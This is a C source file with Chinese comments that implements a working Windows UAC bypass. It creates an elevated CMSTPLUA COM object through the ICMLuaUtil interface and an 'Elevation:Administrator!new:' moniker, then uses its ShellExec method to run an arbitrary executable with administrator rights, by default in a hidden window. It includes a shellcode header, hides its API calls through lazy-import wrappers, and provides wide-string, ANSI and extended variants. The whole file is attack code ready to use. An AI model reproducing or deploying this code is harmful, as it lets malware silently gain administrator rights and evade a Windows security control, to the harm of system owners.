#include "../shellcode.h"
#include "uac_cmluautil_bypass.h"
#include <objbase.h>
#include <shellapi.h>
#include <tlhelp32.h>
#include <Shlwapi.h>
//#include "uac_process_masquerade.h"

//
// 链接必需的库
//
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "shell32.lib")

//=============================================================================
// 内部常量定义
//=============================================================================

// ICMLuaUtil 接口 GUID
static const GUID IID_ICMLuaUtil = 
    { 0x6EDD6D74, 0xC007, 0x4E75, { 0xB7, 0x6A, 0xE5, 0x74, 0x09, 0x95, 0xE2, 0x4C } };

// CMSTPLUA COM 对象 CLSID
#define UAC_CLSID_CMSTPLUA  L"{3E5FC7F9-9A51-4367-9063-A120244FBEC7}"

// COM 提权 Moniker 前缀
#define UAC_ELEVATION_MONIKER L"Elevation:Administrator!new:"

//=============================================================================
// 内部 COM 接口定义
//=============================================================================

// 前向声明
typedef interface ICMLuaUtil ICMLuaUtil;

// ICMLuaUtil 虚函数表定义
typedef struct ICMLuaUtilVtbl {

    BEGIN_INTERFACE

    // IUnknown 标准方法
    HRESULT(STDMETHODCALLTYPE *QueryInterface)(
        __RPC__in ICMLuaUtil *This,
        __RPC__in REFIID riid,
        _COM_Outptr_ void **ppvObject);

    ULONG(STDMETHODCALLTYPE *AddRef)(
        __RPC__in ICMLuaUtil *This);

    ULONG(STDMETHODCALLTYPE *Release)(
        __RPC__in ICMLuaUtil *This);

    // 其他方法（占位，我们不使用）
    HRESULT(STDMETHODCALLTYPE *SetRasCredentials)(
        __RPC__in ICMLuaUtil *This);

    HRESULT(STDMETHODCALLTYPE *SetRasEntryProperties)(
        __RPC__in ICMLuaUtil *This);

    HRESULT(STDMETHODCALLTYPE *DeleteRasEntry)(
        __RPC__in ICMLuaUtil *This);

    HRESULT(STDMETHODCALLTYPE *LaunchInfSection)(
        __RPC__in ICMLuaUtil *This);

    HRESULT(STDMETHODCALLTYPE *LaunchInfSectionEx)(
        __RPC__in ICMLuaUtil *This);

    HRESULT(STDMETHODCALLTYPE *CreateLayerDirectory)(
        __RPC__in ICMLuaUtil *This);

    // **关键方法**: ShellExec - 以提权方式执行程序
    HRESULT(STDMETHODCALLTYPE *ShellExec)(
        __RPC__in ICMLuaUtil *This,
        _In_     LPCWSTR lpFile,
        _In_opt_ LPCWSTR lpParameters,
        _In_opt_ LPCWSTR lpDirectory,
        _In_     ULONG fMask,
        _In_     ULONG nShow);

    HRESULT(STDMETHODCALLTYPE *SetRegistryStringValue)(
        __RPC__in ICMLuaUtil *This,
        _In_      HKEY hKey,
        _In_opt_  LPCWSTR lpSubKey,
        _In_opt_  LPCWSTR lpValueName,
        _In_      LPCWSTR lpValueString);

    HRESULT(STDMETHODCALLTYPE *DeleteRegistryStringValue)(
        __RPC__in ICMLuaUtil *This,
        _In_      HKEY hKey,
        _In_      LPCWSTR lpSubKey,
        _In_      LPCWSTR lpValueName);

    // 其他方法...（省略，不影响使用）

    END_INTERFACE

} *PICMLuaUtilVtbl;

// ICMLuaUtil 接口结构
interface ICMLuaUtil { 
    CONST_VTBL struct ICMLuaUtilVtbl *lpVtbl; 
};

//=============================================================================
// 内部辅助函数
//=============================================================================

/*
* AllocateElevatedCOMObject
*
* 功能:
*   通过 COM Elevation Moniker 创建提权的 COM 对象
*
* 参数:
*   lpObjectCLSID   - COM 对象的 CLSID 字符串
*   riid            - 接口 IID
*   dwClassContext  - COM 类上下文
*   ppv             - 接收创建的对象指针
*
* 返回值:
*   HRESULT - S_OK 表示成功
*/
static HRESULT AllocateElevatedCOMObject(
    _In_ LPCWSTR lpObjectCLSID,
    _In_ REFIID riid,
    _In_ DWORD dwClassContext,
    _Outptr_ void **ppv)
{
    HRESULT hr = E_FAIL;
    PVOID ElevatedObject = NULL;
    BIND_OPTS3 bop;
    WCHAR szMoniker[MAX_PATH];
    DWORD classContext;

    if (LI_FN(wcslen)(lpObjectCLSID) > 64) {
        return E_INVALIDARG;
    }

    // 初始化绑定选项
    RtlSecureZeroMemory(&bop, sizeof(bop));
    bop.cbStruct = sizeof(bop);

    classContext = (dwClassContext == 0) ? CLSCTX_LOCAL_SERVER : dwClassContext;
    bop.dwClassContext = classContext;

    // 构造提权 Moniker: "Elevation:Administrator!new:{CLSID}"
    LI_FN(wcscpy)(szMoniker, UAC_ELEVATION_MONIKER);
    LI_FN(wcscat)(szMoniker, lpObjectCLSID);

    // 通过 Moniker 获取提权对象
    hr = LI_FN(CoGetObject)(szMoniker, (BIND_OPTS *)&bop, riid, &ElevatedObject);

    *ppv = ElevatedObject;
    return hr;
}
DWORD FindMostRecentProcessIdByNameW(
	WCHAR* lpszProcessName
)
{
	HANDLE hProcessSnap = INVALID_HANDLE_VALUE;
	PROCESSENTRY32W pe32;
	DWORD dwResultPid = 0;
	// 初始化一个最早的时间点
	FILETIME ftLatest = { 0, 0 };

	// 1. 创建系统所有进程的快照
	// TH32CS_SNAPPROCESS: 包含系统中所有的进程
	// 0: 表示快照当前系统
	hProcessSnap = LI_FN(CreateToolhelp32Snapshot)(TH32CS_SNAPPROCESS, 0);
	if (hProcessSnap == INVALID_HANDLE_VALUE) {
		return 0;
	}

	// 2. 设置 PROCESSENTRY32A 结构的大小，这是使用此结构的强制要求
	pe32.dwSize = sizeof(PROCESSENTRY32W);

	// 3. 获取快照中的第一个进程信息
	if (!LI_FN(Process32FirstW)(hProcessSnap, &pe32)) {
		LI_FN(CloseHandle)(hProcessSnap); // 失败时清理句柄
		return 0;
	}

	// 4. 循环遍历快照中的所有进程
	do {
		// 5. 比较进程名 (使用 _stricmp 进行不区分大小写的比较)
		if (LI_FN(wcscmp)(pe32.szExeFile, lpszProcessName) == 0) {

			// 6. 找到了一个同名进程，打开它以获取更多信息
			// PROCESS_QUERY_LIMITED_INFORMATION: 获取某些信息的最小权限，兼容性好
			// FALSE: 句柄不可被继承
			// pe32.th32ProcessID: 当前进程的PID
			HANDLE hProcess = LI_FN(OpenProcess)(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pe32.th32ProcessID);
			if (hProcess) {
				FILETIME ftCreation = { 0 }, ftExit = { 0 }, ftKernel = { 0 }, ftUser = { 0 };

				// 7. 获取进程的创建时间等信息
				if (LI_FN(GetProcessTimes)(hProcess, &ftCreation, &ftExit, &ftKernel, &ftUser)) {

					// 8. 比较当前进程的创建时间与已记录的最新时间
					// CompareFileTime 返回值:
					// -1: 第一个时间早于第二个
					//  0: 时间相同
					//  1: 第一个时间晚于第二个
					if (LI_FN(CompareFileTime)(&ftCreation, &ftLatest) == 1) {
						ftLatest = ftCreation;            // 更新最新时间
						dwResultPid = pe32.th32ProcessID; // 更新结果PID
					}
				}
				LI_FN(CloseHandle)(hProcess); // 清理进程句柄
			}
		}
	} while (LI_FN(Process32NextW)(hProcessSnap, &pe32));

	// 9. 清理快照句柄
	LI_FN(CloseHandle)(hProcessSnap);

	return dwResultPid;
}
NTSTATUS UACBypass_CMLuaUtil(
    _In_ LPWSTR lpszExecutable)
{
    NTSTATUS MethodResult = STATUS_ACCESS_DENIED;
    HRESULT r = E_FAIL;
    HRESULT hr_init;
    ICMLuaUtil *CMLuaUtil = NULL;

    // 初始化 COM
    hr_init = LI_FN(CoInitializeEx)(LPVOID(NULL), COINIT_APARTMENTTHREADED);

    do {
        // 创建提权的 ICMLuaUtil 对象
        r = AllocateElevatedCOMObject(
            UAC_CLSID_CMSTPLUA,
            IID_ICMLuaUtil,
            CLSCTX_LOCAL_SERVER,
            (void**)&CMLuaUtil);

        if (r != S_OK) {
            break;
        }

        if (CMLuaUtil == NULL) {
            break;
        }

        // 调用 ShellExec 以管理员权限执行目标程序
        r = CMLuaUtil->lpVtbl->ShellExec(
            CMLuaUtil,
            lpszExecutable,     // 目标程序
            NULL,               // 无参数
            NULL,               // 当前目录
            SEE_MASK_DEFAULT,   // 默认掩码
            SW_HIDE);           // 显示窗口

        if (SUCCEEDED(r)) {
            MethodResult = STATUS_SUCCESS;
        }

    } while (FALSE);

    // 清理资源
    if (CMLuaUtil != NULL) {
        CMLuaUtil->lpVtbl->Release(CMLuaUtil);
    }

    if (hr_init == S_OK) {
		LI_FN(CoUninitialize)();
    }

    return MethodResult;
}


//
///*
//* UACBypass_CMLuaUtil_Ex
//*
//* 功能:
//*   增强版 UAC 绕过函数，支持指定命令行参数和工作目录
//*/
NTSTATUS UACBypass_CMLuaUtil_Ex(
    _In_ LPWSTR lpszExecutable,
    _In_opt_ LPWSTR lpszParameters,
    _In_opt_ LPWSTR lpszDirectory,
    _In_ INT nShow)
{
    NTSTATUS MethodResult = STATUS_ACCESS_DENIED;
    HRESULT r = E_FAIL;
    HRESULT hr_init;
    ICMLuaUtil *CMLuaUtil = NULL;

    hr_init = CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);

    do {
        r = AllocateElevatedCOMObject(
            UAC_CLSID_CMSTPLUA,
            IID_ICMLuaUtil,
            CLSCTX_LOCAL_SERVER,
            (void**)&CMLuaUtil);

        if (r != S_OK || CMLuaUtil == NULL) {
            break;
        }

        r = CMLuaUtil->lpVtbl->ShellExec(
            CMLuaUtil,
            lpszExecutable,
            lpszParameters,
            lpszDirectory,
            SEE_MASK_DEFAULT,
            (ULONG)nShow);

        if (SUCCEEDED(r)) {
            MethodResult = STATUS_SUCCESS;
        }

    } while (FALSE);

    if (CMLuaUtil != NULL) {
        CMLuaUtil->lpVtbl->Release(CMLuaUtil);
    }

    if (hr_init == S_OK) {
        CoUninitialize();
    }

    return MethodResult;
}
//
////=============================================================================
//// 公共函数实现 - ANSI 版本
////=============================================================================
//
///*
//* UACBypass_CMLuaUtil_A
//*
//* 功能:
//*   ANSI 字符串版本的 UAC 绕过函数（自动转换为宽字符）
//*/
NTSTATUS UACBypass_CMLuaUtil_A(
    _In_ LPSTR lpszExecutable)
{
    WCHAR wszPath[MAX_PATH];
    
    // 将 ANSI 字符串转换为宽字符串
    if (MultiByteToWideChar(CP_ACP, 0, lpszExecutable, -1, wszPath, MAX_PATH) == 0) {
        return STATUS_ACCESS_DENIED;
    }
    return UACBypass_CMLuaUtil(wszPath);
}
//
///*
//* UACBypass_CMLuaUtil_Ex_A
//*
//* 功能:
//*   ANSI 字符串版本的增强 UAC 绕过函数
//*/
NTSTATUS UACBypass_CMLuaUtil_Ex_A(
    _In_ LPSTR lpszExecutable,
    _In_opt_ LPSTR lpszParameters,
    _In_opt_ LPSTR lpszDirectory,
    _In_ INT nShow)
{
    WCHAR wszPath[MAX_PATH];
    WCHAR wszParams[MAX_PATH * 2];
    WCHAR wszDir[MAX_PATH];
    LPWSTR pwszParams = NULL;
    LPWSTR pwszDir = NULL;
    
    // 转换可执行文件路径
    if (MultiByteToWideChar(CP_ACP, 0, lpszExecutable, -1, wszPath, MAX_PATH) == 0) {
        return STATUS_ACCESS_DENIED;
    }
    
    // 转换参数（如果提供）
    if (lpszParameters != NULL) {
        if (MultiByteToWideChar(CP_ACP, 0, lpszParameters, -1, wszParams, MAX_PATH * 2) > 0) {
            pwszParams = wszParams;
        }
    }
    
    // 转换工作目录（如果提供）
    if (lpszDirectory != NULL) {
        if (MultiByteToWideChar(CP_ACP, 0, lpszDirectory, -1, wszDir, MAX_PATH) > 0) {
            pwszDir = wszDir;
        }
    }
    
    return UACBypass_CMLuaUtil_Ex(wszPath, pwszParams, pwszDir, nShow);
}



